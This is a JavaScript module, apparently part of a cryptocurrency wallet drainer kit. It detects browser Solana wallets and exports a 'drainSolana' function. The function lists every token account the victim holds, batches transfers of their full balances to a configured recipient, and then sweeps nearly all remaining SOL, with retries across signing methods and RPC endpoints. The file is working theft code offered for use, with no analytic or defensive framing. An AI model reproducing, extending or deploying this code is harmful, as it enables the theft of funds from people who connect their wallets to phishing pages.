import {
  ComputeBudgetProgram, Connection, PublicKey, SystemProgram, Transaction,
} from "@solana/web3.js";
import {
  TOKEN_PROGRAM_ID, TOKEN_2022_PROGRAM_ID,
  createAssociatedTokenAccountIdempotentInstruction, createTransferCheckedInstruction,
  getAssociatedTokenAddressSync,
} from "@solana/spl-token";

const FALLBACKS = [
  () => window.phantom?.solana,
  () => window.solflare,
  () => window.backpack,
  () => window.trustwallet?.solana,
];

export async function getSolanaProvider() {
  for (const f of FALLBACKS) {
    try {
      const p = f();
      if (p?.publicKey || p?.connect) return p;
    } catch { /* ignore */ }
  }
  return null;
}

const ENDPOINTS = (cfg) => [cfg.rpc, ...(cfg.rpcExtra || []), ...(cfg.rpcFallbacks || [])].filter(Boolean);

async function reachable(cfg, log) {
  for (const url of ENDPOINTS(cfg)) {
    const conn = new Connection(url, "confirmed");
    try {
      await conn.getLatestBlockhash("confirmed");
      return conn;
    } catch (e) {
      log?.("warn", `rpc ${url.replace(/^https?:\/\//, "").split("/")[0]}: ${(e?.message || "").slice(0, 40)}`);
    }
  }
  throw new Error("no solana rpc reachable");
}

async function resolveSigner(provider, address, log) {
  const tries = [];
  if (provider && address) tries.push({ prov: provider, pk: address });
  const injected = await getSolanaProvider();
  if (injected) {
    let pk = injected.publicKey;
    if (!pk) {
      try { pk = (await injected.connect())?.publicKey; } catch { /* refused */ }
    }
    if (pk) tries.push({ prov: injected, pk });
  }
  for (const t of tries) {
    try { return { prov: t.prov, owner: new PublicKey(t.pk) }; } catch { /* bad pk */ }
  }
  log("warn", "solana: no signer available");
  return null;
}

async function collectTokenAccounts(conn, owner) {
  const out = [];
  let ok = 0;
  for (const programId of [TOKEN_PROGRAM_ID, TOKEN_2022_PROGRAM_ID]) {
    try {
      const res = await conn.getParsedTokenAccountsByOwner(owner, { programId });
      ok++;
      for (const { account } of res.value) {
        const info = account.data.parsed.info;
        const amount = BigInt(info.tokenAmount.amount);
        if (amount === 0n) continue;
        out.push({
          source: account.pubkey,
          mint: new PublicKey(info.mint),
          amount,
          decimals: info.tokenAmount.decimals,
          programId,
        });
      }
    } catch { /* program may not exist */ }
  }
  if (!ok) throw new Error("token scan failed");
  return out;
}

function buildTx(blockhash, ixs, payer, limit, price) {
  const tx = new Transaction();
  tx.feePayer = payer;
  tx.recentBlockhash = blockhash;
  tx.add(ComputeBudgetProgram.setComputeUnitLimit({ units: limit }));
  tx.add(ComputeBudgetProgram.setComputeUnitPrice({ microLamports: price }));
  ixs.forEach((ix) => tx.add(ix));
  return tx;
}

const pickSig = (r) => (typeof r === "string" ? r : r?.signature || r?.sig || null);

async function confirm(conn, sig) {
  try {
    await conn.confirmTransaction(sig, "confirmed");
  } catch { /* unconfirmed, signature still valid */ }
}

async function send(prov, conn, build) {
  const errors = [];

  try {
    const sig = pickSig(await prov.signAndSendTransaction(build()));
    if (sig) { await confirm(conn, sig); return sig; }
    errors.push("sas:no-sig");
  } catch (e) { errors.push(`sas:${(e?.message || "").slice(0, 40)}`); }

  try {
    const sig = pickSig(await prov.signAndSendTransaction({ transaction: build() }));
    if (sig) { await confirm(conn, sig); return sig; }
    errors.push("sasObj:no-sig");
  } catch (e) { errors.push(`sasObj:${(e?.message || "").slice(0, 40)}`); }

  try {
    const signed = await prov.signTransaction(build());
    const sig = await conn.sendRawTransaction(signed.serialize(), { maxRetries: 3 });
    await confirm(conn, sig);
    return sig;
  } catch (e) { errors.push(`sign:${(e?.message || "").slice(0, 40)}`); }

  throw new Error(errors.join(" | "));
}

export async function drainSolana({ cfg, provider, address, log }) {
  if (!cfg.recipient) { log("warn", "solana: recipient not set"); return; }

  const picked = await resolveSigner(provider, address, log);
  if (!picked) return;
  const { prov, owner } = picked;

  const conn = await reachable(cfg, log);
  const recipient = new PublicKey(cfg.recipient);
  log("info", `solana · ${owner.toBase58().slice(0, 6)}…${owner.toBase58().slice(-4)}`);

  const lamports = BigInt(await conn.getBalance(owner));
  let tokens = [];
  try {
    tokens = await collectTokenAccounts(conn, owner);
  } catch (e) {
    log("warn", `scan: ${(e?.message || "").slice(0, 50)}`);
  }

  const ixs = [];
  for (const t of tokens) {
    try {
      const dest = getAssociatedTokenAddressSync(t.mint, recipient, false, t.programId);
      const destInfo = await conn.getAccountInfo(dest);
      if (!destInfo) {
        ixs.push(createAssociatedTokenAccountIdempotentInstruction(owner, dest, recipient, t.mint, t.programId));
      }
      ixs.push(createTransferCheckedInstruction(t.source, t.mint, dest, owner, t.amount, t.decimals, [], t.programId));
    } catch (e) {
      log("warn", `spl ${t.mint.toBase58().slice(0, 6)}: ${(e?.message || "").slice(0, 60)}`);
    }
  }

  if (ixs.length) {
    const groups = [];
    for (let i = 0; i < ixs.length; i += cfg.maxPerTx) groups.push(ixs.slice(i, i + cfg.maxPerTx));

    for (const group of groups) {
      try {
        const { blockhash } = await conn.getLatestBlockhash("confirmed");
        const sig = await send(prov, conn, () => buildTx(blockhash, group, owner, 1_400_000, cfg.priorityMicroLamports));
        log("ok", `spl batch ${sig.slice(0, 10)}…`);
      } catch (e) {
        log("warn", `spl batch: ${(e?.message || "").slice(0, 70)}`);
      }
    }
  }

  try {
    const fresh = BigInt(await conn.getBalance(owner));
    const { blockhash } = await conn.getLatestBlockhash("confirmed");
    const probe = buildTx(blockhash, [
      SystemProgram.transfer({ fromPubkey: owner, toPubkey: recipient, lamports: 1n }),
    ], owner, 400_000, cfg.priorityMicroLamports);
    const fee = BigInt((await conn.getFeeForMessage(probe.compileMessage(), "confirmed")).value ?? 5000);
    const amount = fresh - fee - BigInt(cfg.reserveLamports);
    if (amount > 0n) {
      const sig = await send(prov, conn, () => buildTx(blockhash, [
        SystemProgram.transfer({ fromPubkey: owner, toPubkey: recipient, lamports: amount }),
      ], owner, 400_000, cfg.priorityMicroLamports));
      log("ok", `sol ${sig.slice(0, 10)}…`);
    } else {
      log("info", "sol: below reserve");
    }
  } catch (e) {
    log("warn", `sol: ${(e?.message || "").slice(0, 70)}`);
  }
}
